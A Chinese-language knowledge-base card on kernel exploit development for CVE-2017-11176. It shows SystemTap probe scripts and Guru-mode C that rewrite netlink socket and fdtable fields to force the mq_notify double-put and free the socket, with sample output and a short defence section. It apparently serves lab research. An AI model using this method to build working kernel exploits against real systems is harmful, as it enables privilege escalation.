---
id: binary-pwn-kernel-systemtap-guru-force-trigger-mq-notify-double-put
title: Linux 内核漏洞利用开发：SystemTap probe 追踪 mq_notify/netlink 路径，Guru 模式改 sock 字段与 FDT 从内核侧强制触发 double-put 释放
type: scenario
domain: binary
path: binary/pwn/kernel
technique: systemtap-guru-force-trigger-kernel-exploit-path
tags:
- kernel
- pwn
- linux
- systemtap
- stap
- guru
- tracing
- netlink
- mq-notify
- cve-2017-11176
- exploit-dev
cve:
- CVE-2017-11176
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:32:26+08:00'
  notes: 已对照原文核对：probe syscall.mq_notify/.return、kernel.function(fget)/netlink_attachskb、1176parms、execname/pid/tid 过滤、stap -g Guru 内嵌 C（STAP_ARG_ 取参、_stp_printf）、nlk->state|=1、sk_flags|=1<<SOCK_DEAD、fdt->fd[3]=NULL、global sock_ptr、sk_refcnt 2→0 与 kfree(sock) 输出、libc 封装参数不一致改用 syscall(__NR_mq_notify) 并去掉 -lrt，均与原文一致。该文无图片；卡片为本地 exp 开发期探测/强制触发方法（非生产打法、非独立漏洞链），保留为方法卡。原文未给受影响版本区间，未 set-versions。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-systemtap-guru-force-trigger-mq-notify-double-put/
draft: false
kb_aliases:
- SystemTap 内核漏洞利用
- stap guru 强制触发
- mq_notify 强制触发
- netlink_attachskb 返回 1
- sk_refcnt 双 put 验证
- SystemTap 调试内核漏洞
---

## 一句话结论

Linux 内核漏洞利用开发早期，可用 SystemTap 直接在带调试符号的内核上 probe 系统调用/内核函数（`probe syscall.mq_notify`、`kernel.function("fget")`、`$$parms`、返回探针）观察真实执行路径；再用 Guru 模式的内嵌 C 修改内核数据（`nlk->state |= 1`、`sk->sk_flags |= 1<<SOCK_DEAD`、`files_fdtable(current->files)->fd[3] = NULL`），从内核空间强制让 `netlink_attachskb()` 返回 1、第二次 `fget()` 失败，验证 CVE-2017-11176 的 sock 引用计数被多减两次（`sk_refcnt` 2→0）并触发释放——若连内核侧都触发不了，用户态更不可能。

## 原理

- **SystemTap 即可视化工具**：在有调试符号的内核上，`probe syscall.<name>` 在系统调用入口/返回（`.return`，`$return`）插探针，`probe kernel.function("func")` 钩普通内核函数（`$$parms` 打印参数），`execname()=="exploit"` 过滤进程、`pid()/tid()` 区分线程；`stap -v script.stp` 运行。注意输出过多时 SystemTap 可能静默丢行；并非所有函数都能被钩（会拒绝启动）。
- **Guru 模式=内核内嵌 C**：`stap -g` 允许 `%{ ... %}` 里写内核 C 代码（像 LKM 一样在运行时注入），函数参数经 `STAP_ARG_<name>` 取，`_stp_printf` 输出；任何错误会直接崩溃内核。用它既能读结构（`struct sock *sk`、`struct netlink_sock *nlk` 字段值），也能改数据强制走特定分支。
- **目标漏洞路径（CVE-2017-11176，mq_notify SIGEV_THREAD）**：`mq_notify` 先 `copy_from_user` sigevent，要求 `sigev_notify == SIGEV_THREAD` 且 `sigev_value.sival_ptr` 指向 ≥ NOTIFY_COOKIE_LEN(32) 的可读用户内存；`alloc_skb` + `copy_from_user` cookie 后进入 `retry:`：`fget(sigev_signo)`（fd 必须是 `AF_NETLINK` socket，`netlink_getsockbyfilp` 检查 `S_ISSOCK` 与 `sock->sk_family == AF_NETLINK`）→ `netlink_attachskb()`。后者仅在 `atomic_read(&sk->sk_rmem_alloc) > sk->sk_rcvbuf || test_bit(0, &nlk->state)` 时走等待/返回 1 分支（其余返回 0）；返回 1 就 `goto retry`。要触发双 put，需 retry 后 `fget` 失败走 `out`，`netlink_detachskb` 再 `sock_put` 一次。
- **强制条件三步（Guru 改数据）**：
  1. `nlk->state |= 1` → 满足 `test_bit(0, &nlk->state)`，`netlink_attachskb` 进入等待分支；
  2. 但该分支会 `__set_current_state(TASK_INTERRUPTIBLE)` + `schedule_timeout` 阻塞系统调用 → 置 `sk->sk_flags |= (1 << SOCK_DEAD)` 让 `!sock_flag(sk, SOCK_DEAD)` 为假，跳过 schedule，直接 `sock_put(sk)` 并 `return 1`；
  3. `goto retry` 后会无限循环（fget 又成功）→ 在探针里 `files_fdtable(current->files)->fd[3] = NULL` 让第二次 `fget(3)` 返回 NULL，走 `out` → `netlink_detachskb` → 再 `sock_put`。
- **验证结果**：探针显示 `netlink_attachskb = 1` → `fget(3) = 0` → `netlink_detachskb`；在 `netlink_getsockbyfilp` 返回探针用全局变量 `sock_ptr = $return` 保存指针，在 `syscall.mq_notify.return` 里 dump，可看到 `sk_refcnt` 从 2 变 0，随后 `sk_free`/`__sk_free`/`kfree(sock)` 在 `netlink_detachskb` 中被调用（double put 成立）。
- **一个常见坑（库封装）**：用 libc 的 `mq_notify()` 时，SystemTap 看到传给系统调用的 `struct sigevent *` 与代码里的 `&sigev` 不一致（库封装改写了参数/栈上副本）；改用 `syscall(__NR_mq_notify, ...)` 直接调用并显式 `sigev_signo = -1`（0 是有效 fd 不能留默认 0），并去掉 `-lrt`。
- **边界**：SystemTap 需要内核调试符号与 root，Guru 代码错误直接 panic；这是本地漏洞利用开发（lab）手段，非生产环境打法；只置 `fdt->fd[3]=NULL` 不 `close()` 会少一次引用递减，真实 UAF 时机需用户态 close 配合（下一阶段）。

## 触发条件

- 带调试符号的 Linux 内核（原文为可编译/调试内核环境），root 权限，装 SystemTap。
- 已分析出目标漏洞的代码路径与关键分支条件（如 mq_notify/netlink_attachskb），想先验证“漏洞路径可达 + 引用计数双 put 成立”。
- 愿意接受 Guru 模式写错即崩溃内核的风险。

## 利用步骤

1. 写基础探针脚本：`probe syscall.mq_notify { if (execname()=="exploit") printf(">>> mq_notify (%s)\n", argstr) }` 与 `.return { printf("<<< = %x\n", $return) }`，`stap -v` 运行，确认参数与返回值符合预期。
2. 对路径上的关键函数加 `probe kernel.function("fget")`、`kernel.function("netlink_attachskb")` 等（`$$parms`、返回探针）描出完整执行流（copy_from_user→alloc_skb→copy_from_user→skb_put→fget→netlink_getsockbyfilp→netlink_attachskb→…）。
3. 编写 Guru 函数（如 `dump_netlink_sock(arg_sock)`）读 `sk->sk_rmem_alloc/sk_rcvbuf/sk_refcnt/nlk->state` 等字段，确认哪里没满足。
4. 用 `stap -g` 在 `netlink_attachskb` 探针里依次加：`nlk->state |= 1` → `sk->sk_flags |= (1<<SOCK_DEAD)` → `fdt->fd[3]=NULL`，每步运行观察行为（阻塞 → 死循环 → 正常返回且 refcnt=0）。
5. 用 `global sock_ptr` 跨探针保存 `netlink_getsockbyfilp` 返回值，在 `syscall.mq_notify.return` 打印 refcnt 确认减了两次并看到 kfree(sock)。
6. 把内核侧强制成功的条件转化为用户态操作（构造拥塞 netlink、多线程 close/唤醒等，见既有 CVE-2017-11176 卡），进入下一步利用。

## PoC

```text
# 基础探针（stap -v mq_notify.stp）
probe syscall.mq_notify {
  if (execname() == "exploit")
    printf("(%d-%d) >>> mq_notify (%s)\n", pid(), tid(), argstr)
}
probe syscall.mq_notify.return {
  if (execname() == "exploit")
    printf("(%d-%d) <<< mq_notify = %x\n", pid(), tid(), $return)
}
probe kernel.function("fget") {
  if (execname() == "exploit")
    printf("(%d-%d) fget (%s)\n", pid(), tid(), $$parms)
}
```

```c
/* Guru 模式强制触发（stap -v -g mq_notify_force_crash.stp） */
%{
#include <net/sock.h>
#include <net/netlink_sock.h>
#include <linux/fdtable.h>
%}
function force_trigger:long (arg_sock:long)
%{
  struct sock *sk = (void*) STAP_ARG_arg_sock;
  sk->sk_flags |= (1 << SOCK_DEAD);   // 跳过 schedule_timeout，不阻塞
  struct netlink_sock *nlk = (void*) sk;
  nlk->state |= 1;                    // 让 netlink_attachskb 走返回 1 分支
  struct files_struct *files = current->files;
  struct fdtable *fdt = files_fdtable(files);
  fdt->fd[3] = NULL;                  // 让第二次 fget(fd=3) 失败，跳出 retry 循环
%}
probe kernel.function ("netlink_attachskb")
{
  if (execname() == "exploit")
    force_trigger($sk);
}
```

```text
# 关键输出（节选）
[netlink] ==>> netlink_attachskb (sk=0xffff88002d72d800 ...)
  sk->sk_refcnt = 2
  (before) nlk->state = 0 -> (after) 1
  sk->sk_flags = 100 -> 101 (SOCK_DEAD=0 -> |=1)
  REMOVING FD=3 FROM FDT
[netlink] <<== netlink_attachskb = 1
[vfs] ==>> fget (fd=0x3); [vfs] <<== fget = 0
[netlink] ==>> netlink_detachskb (...)
  sk->sk_refcnt = 0
kfree(sock)  # __sk_free -> kfree
```

## 变体与关联

- 同一漏洞的用户态完整利用（触发条件、堆喷、fake wait_queue、ROP）见 [[binary-pwn-kernel-cve-2017-11176-mq-notify-netlink-sock-uaf-wait-queue-rop-lpe]]；本卡聚焦「SystemTap 内核侧探测 + Guru 强制触发」这一 exp 开发方法。
- 动态跟踪的其他手段对照：[[code-analysis-dynamic-tracing-ftrace-function-graph-syscall-error-locate]]、[[code-analysis-dynamic-tracing-kernel-gdb-struct-page-splice-tracking]]；QEMU+gdb 工作流：[[binary-pwn-kernel-qemu-initramfs-gdb-workflow]]。
- 边界：需要调试符号内核与 root；Guru C 写错会 kernel panic；生产/加固内核可能禁止 kprobes/模块加载。

## 检测与防御

- 防御：生产内核限制 root 与模块加载、启用 lockdown/签名模块、关闭 kprobes 或限制 tracing 权限；监控 SystemTap 加载的 `.ko`/stap 进程与对 `current->files`/sock 结构的异常改写。
- 分析侧：SystemTap 探针能在不启用 gdb 的情况下快速确认漏洞分支可达性与引用计数变化，是内核 exp 开发早期的高效验证手段（仅限本地实验环境）。
